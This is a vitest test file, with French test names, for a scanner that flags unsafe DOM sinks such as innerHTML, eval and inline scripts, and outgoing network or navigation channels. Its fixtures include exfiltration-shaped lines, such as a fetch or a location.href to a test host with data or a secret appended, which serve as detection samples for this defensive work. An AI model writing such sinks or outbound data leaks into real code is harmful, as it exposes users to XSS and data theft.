import { describe, expect, it } from 'vitest';
import { scanText } from './check-unsafe-sinks.mjs';

const ids = (text, kind = 'source') => scanText(text, kind).map((f) => f.id);

describe('check-unsafe-sinks : code source', () => {
  it.each([
    ['el.innerHTML = payload;', 'inner-html'],
    ['el.outerHTML = payload;', 'outer-html'],
    ['el.insertAdjacentHTML("beforeend", x);', 'insert-adjacent-html'],
    ['el.setHTMLUnsafe(x);', 'set-html-unsafe'],
    ['range.createContextualFragment(x);', 'contextual-fragment'],
    ['document.write(x);', 'document-write'],
    ['const r = eval(code);', 'eval'],
    ['const f = new Function("a", body);', 'new-function'],
    ['setTimeout("alert(1)", 10);', 'string-timer'],
    ['frame.srcdoc = html;', 'srcdoc'],
    ['el.setAttribute("onclick", js);', 'on-attribute'],
  ])('détecte %s', (code, expected) => {
    expect(ids(code)).toContain(expected);
  });

  it.each([
    'el.textContent = payload;',
    'const node = document.createTextNode(payload);',
    '// Ne jamais utiliser innerHTML ici (commentaire)',
    'retrieval(x); medieval(y);',
    'setTimeout(() => done(), 10);',
    'el.setAttribute("aria-label", label);',
  ])('ignore le code sûr : %s', (code) => {
    expect(ids(code)).toEqual([]);
  });

  it.each([
    ['await fetch("https://x.test/?q=" + data);', 'net-fetch'],
    ['window.fetch(url);', 'net-fetch'],
    ['const x = new XMLHttpRequest();', 'net-xhr'],
    ['new WebSocket("wss://x.test");', 'net-websocket'],
    ['navigator.sendBeacon(url, data);', 'net-beacon'],
    ['new EventSource("/stream");', 'net-eventsource'],
    ['new RTCPeerConnection(cfg);', 'net-webrtc'],
    ['new Worker("https://x.test/w.js");', 'net-worker'],
    ['importScripts("https://x.test/a.js");', 'net-worker'],
    ['location.href = "https://x.test/?d=" + secret;', 'nav-location'],
    ['window.location.assign(url);', 'nav-location'],
    ['location.replace(url);', 'nav-location'],
    ['window.location = url;', 'nav-location'],
    ['window.open(url);', 'nav-window-open'],
  ])('détecte le canal sortant %s', (code, expected) => {
    expect(ids(code)).toContain(expected);
  });

  it.each([
    'window.location.hash = routeHref(id);',
    'if (location.href === expected) return;',
    'const prefetchHint = prefetch(x);',
    'history.replaceState(null, "", canonical);',
  ])('autorise la navigation interne et le code sûr : %s', (code) => {
    expect(ids(code)).toEqual([]);
  });

  it('borne l\'extrait sur une ligne minifiée et centre la correspondance', () => {
    const line = `${'a'.repeat(5000)};fetch(u);${'b'.repeat(5000)}`;
    const [finding] = scanText(line, 'source');
    expect(finding?.excerpt.length).toBeLessThanOrEqual(122);
    expect(finding?.excerpt).toContain('fetch(u)');
  });

  it('rapporte le numéro de ligne exact', () => {
    const findings = scanText('const a = 1;\nconst b = 2;\nel.innerHTML = a;', 'source');
    expect(findings).toHaveLength(1);
    expect(findings[0]?.line).toBe(3);
  });
});

describe('check-unsafe-sinks : HTML', () => {
  it('accepte un script externe', () => {
    expect(ids('<script type="module" src="/src/main.ts"></script>', 'html')).toEqual([]);
  });
  it.each([
    ['<script>alert(1)</script>', 'inline-script'],
    ['<button onclick="x()">', 'inline-handler'],
    ['<div style="color:red">', 'inline-style-attr'],
    ['<style>body{}</style>', 'inline-style-tag'],
  ])('détecte %s', (html, expected) => {
    expect(ids(html, 'html')).toContain(expected);
  });
});
